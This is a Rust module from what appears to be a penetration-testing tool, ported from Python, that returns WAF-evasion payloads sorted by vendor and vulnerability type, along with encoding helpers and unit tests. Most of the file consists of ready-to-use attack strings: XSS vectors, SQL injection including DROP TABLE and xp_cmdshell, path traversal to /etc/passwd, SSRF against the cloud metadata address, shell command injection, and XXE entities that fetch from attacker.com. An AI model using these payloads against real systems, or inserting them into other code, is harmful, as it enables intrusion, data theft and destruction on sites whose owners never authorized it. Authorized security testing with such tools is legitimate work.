//! WAF Bypass Module — port of modules/waf_bypass.py.
//! WAF-specific payloads with multiple encodings.

use base64::Engine;
use serde_json::{json, Value};

use crate::core::{EngagementState, Finding, Severity};
use crate::util::url_quote_strict;

// ── Encoding helpers ─────────────────────────────────────────────────────────

pub fn url_encode(s: &str) -> String {
    url_quote_strict(s)
}

pub fn double_url_encode(s: &str) -> String {
    url_quote_strict(&url_quote_strict(s))
}

pub fn html_entity_encode(s: &str) -> String {
    s.chars().map(|c| format!("&#{};", c as u32)).collect()
}

pub fn unicode_encode(s: &str) -> String {
    s.chars().map(|c| format!("\\u{:04x}", c as u32)).collect()
}

pub fn base64_encode(s: &str) -> String {
    base64::engine::general_purpose::STANDARD.encode(s.as_bytes())
}

pub fn mixed_case(s: &str) -> String {
    s.chars()
        .enumerate()
        .map(|(i, c)| {
            if i % 2 == 0 {
                c.to_uppercase().collect::<String>()
            } else {
                c.to_lowercase().collect::<String>()
            }
        })
        .collect()
}

// ── Payload definitions ──────────────────────────────────────────────────────

fn cloudflare(vuln: &str) -> &'static [&'static str] {
    match vuln {
        "xss" => &[
            "<svg/onload=alert(1)>",
            "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>>",
            "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;49&#41;>",
            "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
            "<details open ontoggle=alert(1)>",
            "<input onfocus=alert(1) autofocus>",
            "'-alert(1)-'",
            "\"><img src=1 onerror=alert(1)>",
        ],
        "sqli" => &[
            "' OR 1=1--",
            "' /*!50000OR*/ 1=1--",
            "' OR 'x'='x",
            "1' /*!AND*/ 1=1--",
            "' /*!UNION*/ /*!SELECT*/ 1,2,3--",
            "1' AND 1=1 #",
            "' OR 1=1 LIMIT 1 --",
        ],
        "lfi" => &[
            "....//....//....//etc//passwd",
            "..%252f..%252f..%252fetc%252fpasswd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
        ],
        _ => &[],
    }
}

fn modsecurity(vuln: &str) -> &'static [&'static str] {
    match vuln {
        "xss" => &[
            "<ScRiPt>alert(1)</ScRiPt>",
            "<img src=1 href=1 onerror=\"javascript:alert(1)\">",
            "<<SCRIPT>alert(1)//<</SCRIPT>",
            "<svg><script>alert&#40;1&#41;</script>",
            "<!--[if IE]><script>alert(1)</script><![endif]-->",
            "<object data=\"javascript:alert(1)\">",
        ],
        "sqli" => &[
            "' OR 1=1 #",
            "admin'--",
            "' UNION SELECT null,null--",
            "' OR '1'='1'/*",
            "1 AND 1=1/*",
            "1'; WAITFOR DELAY '0:0:5'--",
        ],
        "rce" => &[
            "; ls -la",
            "| whoami",
            "`id`",
            "$(id)",
            "; cat /etc/passwd",
            "& dir",
        ],
        _ => &[],
    }
}

fn akamai(vuln: &str) -> &'static [&'static str] {
    match vuln {
        "xss" => &[
            "<script>alert`1`</script>",
            "<img src onerror=alert(1)>",
            "<svg><animate onbegin=alert(1) attributeName=x>",
            "jaVasCript:alert(1)",
            "<a href=\"data:text/html,<script>alert(1)</script>\">",
        ],
        "sqli" => &[
            "' OR/**/1=1--",
            "' UNION/**/SELECT/**/1,2,3--",
            "';EXEC xp_cmdshell('whoami')--",
            "1 OR 1=1",
            "' OR 'unusual'='unusual",
        ],
        _ => &[],
    }
}

fn f5(vuln: &str) -> &'static [&'static str] {
    match vuln {
        "xss" => &[
            "<script/x>alert(1)</script>",
            "<SCRIPT SRC=//xss.rocks></SCRIPT>",
            "<IMG SRC=\"javascript:alert(String.fromCharCode(88,83,83))\">",
            "%3cscript%3ealert(1)%3c/script%3e",
            "&#60;script&#62;alert(1)&#60;/script&#62;",
        ],
        "sqli" => &[
            "' OR 1--",
            "' OR 'a'='a",
            "; SELECT * FROM users--",
            "1' RLIKE 1--",
        ],
        "ssrf" => &[
            "http://169.254.169.254/",
            "http://[::1]/",
            "http://localhost/",
            "http://0.0.0.0/",
            "http://2130706433/",
        ],
        _ => &[],
    }
}

fn generic(vuln: &str) -> &'static [&'static str] {
    match vuln {
        "xss" => &[
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "'\"><img src=x onerror=alert(document.domain)>",
            "<body onload=alert(1)>",
            "javascript:alert(1)",
            "<iframe src=javascript:alert(1)>",
            "<math><mtext></p><script>alert(1)</script>",
        ],
        "sqli" => &[
            "' OR '1'='1",
            "' OR 1=1--",
            "' UNION SELECT 1,2,3--",
            "1; DROP TABLE users--",
            "' AND SLEEP(5)--",
            "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects))--",
            "' OR EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
        ],
        "lfi" => &[
            "../../../../etc/passwd",
            "....//....//....//etc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%252f..%252f..%252fetc%252fpasswd",
            "/etc/passwd%00",
            "php://filter/convert.base64-encode/resource=/etc/passwd",
        ],
        "xxe" => &[
            "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
            "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"http://attacker.com/xxe\">]><foo>&xxe;</foo>",
            "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"http://attacker.com/evil.dtd\"> %xxe;]><foo/>",
        ],
        "ssrf" => &[
            "http://127.0.0.1:80",
            "http://localhost/admin",
            "http://169.254.169.254/latest/meta-data/",
            "http://[::1]:80",
            "http://0.0.0.0:80",
            "http://2130706433/",
            "file:///etc/passwd",
            "dict://localhost:6379/info",
        ],
        "rce" => &[
            "; id",
            "| id",
            "`id`",
            "$(id)",
            "; cat /etc/passwd",
            "& whoami",
            "\r\nid",
        ],
        "path_traversal" => &[
            "../../../../etc/passwd",
            "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
            "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%2F..%2Fetc%2Fpasswd",
            "..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts",
        ],
        _ => &[],
    }
}

pub fn waf_known(waf_type: &str) -> bool {
    matches!(waf_type, "Cloudflare" | "ModSecurity" | "Akamai" | "F5" | "Generic")
}

/// Get WAF bypass payloads for a specific WAF and vulnerability type.
pub fn get_payloads(waf_type: &str, vuln_type: &str, with_encodings: bool) -> Vec<String> {
    let waf_key = if waf_known(waf_type) { waf_type } else { "Generic" };
    let vuln_lower = vuln_type.to_lowercase();

    let mut base: Vec<String> = match waf_key {
        "Cloudflare" => cloudflare(&vuln_lower).iter().map(|s| s.to_string()).collect(),
        "ModSecurity" => modsecurity(&vuln_lower).iter().map(|s| s.to_string()).collect(),
        "Akamai" => akamai(&vuln_lower).iter().map(|s| s.to_string()).collect(),
        "F5" => f5(&vuln_lower).iter().map(|s| s.to_string()).collect(),
        _ => Vec::new(),
    };
    if base.is_empty() {
        base = generic(&vuln_lower).iter().map(|s| s.to_string()).collect();
    }
    if !with_encodings {
        return base;
    }
    let mut encoded = base.clone();
    for p in base.iter().take(3) {
        encoded.push(url_encode(p));
        encoded.push(double_url_encode(p));
        if vuln_lower == "xss" {
            encoded.push(html_entity_encode(p));
        }
    }
    encoded
}

/// Given a WAF name and list of vuln types, return payloads per type.
pub fn suggest_bypass_payloads(waf: &str, vulns_detected: &[String]) -> Vec<(String, Vec<String>)> {
    let defaults = ["xss", "sqli", "lfi", "ssrf"];
    let vuln_types: Vec<String> = if vulns_detected.is_empty() {
        defaults.iter().map(|s| s.to_string()).collect()
    } else {
        vulns_detected.to_vec()
    };
    vuln_types
        .iter()
        .map(|vt| (vt.clone(), get_payloads(waf, vt, true)))
        .collect()
}

/// Analyze WAFs and attach bypass payloads to state.waf_bypass_data.
pub fn run_waf_bypass_analysis(state: &mut EngagementState) -> Value {
    let mut results = serde_json::Map::new();
    let web = state.web_data.clone();
    for (port, wdata) in &web {
        let waf = wdata.waf.clone().unwrap_or_else(|| "Generic".to_string());
        let vulns: Vec<String> = ["xss", "sqli", "lfi", "ssrf", "rce"]
            .iter()
            .map(|s| s.to_string())
            .collect();
        let payloads = suggest_bypass_payloads(&waf, &vulns);
        let total: usize = payloads.iter().map(|(_, v)| v.len()).sum();
        let payloads_json: serde_json::Map<String, Value> = payloads
            .iter()
            .map(|(k, v)| (k.clone(), json!(v)))
            .collect();
        results.insert(
            port.clone(),
            json!({"waf": waf, "payloads": Value::Object(payloads_json)}),
        );

        if waf != "Generic" {
            state.add_finding(
                Finding::new(
                    format!("WAF Bypass Payloads Generated: {waf}"),
                    Severity::Info,
                    format!("WAF-specific bypass payloads generated for {waf} on port {port}."),
                )
                .evidence(format!("Total payload variants: {total}"))
                .mitre("Defense Evasion", "T1562.001 - Disable or Modify Tools")
                .remediation("Test these payloads only in authorized engagements.")
                .phase("web"),
            );
        }
    }
    let value = Value::Object(results);
    state.waf_bypass_data = value.clone();
    value
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::core::{Mode, PortWebData};

    #[test]
    fn test_encoding_helpers() {
        assert_eq!(url_encode("a b<c>"), "a%20b%3Cc%3E");
        assert_eq!(double_url_encode("a b"), "a%2520b");
        assert_eq!(html_entity_encode("ab"), "&#97;&#98;");
        assert_eq!(unicode_encode("ab"), "\\u0061\\u0062");
        assert_eq!(base64_encode("abc"), "YWJj");
        assert_eq!(mixed_case("alert"), "AlErT");
    }

    #[test]
    fn test_get_payloads_known_waf() {
        let p = get_payloads("Cloudflare", "xss", false);
        assert_eq!(p.len(), 8);
        assert_eq!(p[0], "<svg/onload=alert(1)>");
        let p = get_payloads("cloudflare", "xss", false); // unknown casing → Generic
        assert_eq!(p, get_payloads("Nope", "xss", false));
    }

    #[test]
    fn test_get_payloads_fallback_to_generic() {
        // Cloudflare has no rce payloads → falls back to Generic rce
        let p = get_payloads("Cloudflare", "rce", false);
        assert_eq!(p, get_payloads("Generic", "rce", false));
        assert!(p.contains(&"; id".to_string()));
    }

    #[test]
    fn test_get_payloads_with_encodings_xss() {
        let base = get_payloads("Generic", "xss", false);
        let enc = get_payloads("Generic", "xss", true);
        // 8 base + 3*(url + double_url + html_entity) = 17
        assert_eq!(enc.len(), base.len() + 9);
        assert_eq!(enc[base.len()], url_encode(&base[0]));
    }

    #[test]
    fn test_get_payloads_with_encodings_non_xss() {
        let base = get_payloads("Generic", "sqli", false);
        let enc = get_payloads("Generic", "sqli", true);
        assert_eq!(enc.len(), base.len() + 6);
    }

    #[test]
    fn test_suggest_bypass_payloads_defaults() {
        let r = suggest_bypass_payloads("Generic", &[]);
        let keys: Vec<&str> = r.iter().map(|(k, _)| k.as_str()).collect();
        assert_eq!(keys, vec!["xss", "sqli", "lfi", "ssrf"]);
    }

    #[test]
    fn test_run_waf_bypass_analysis() {
        let mut state = EngagementState::new("x", Mode::Pentest);
        state.web_data.push((
            "80".to_string(),
            PortWebData {
                base_url: "http://x".into(),
                waf: Some("Cloudflare".into()),
                ..Default::default()
            },
        ));
        let res = run_waf_bypass_analysis(&mut state);
        assert!(res.get("80").is_some());
        assert_eq!(res["80"]["waf"], "Cloudflare");
        assert!(state.findings.iter().any(|f| f.title == "WAF Bypass Payloads Generated: Cloudflare"));
    }
}
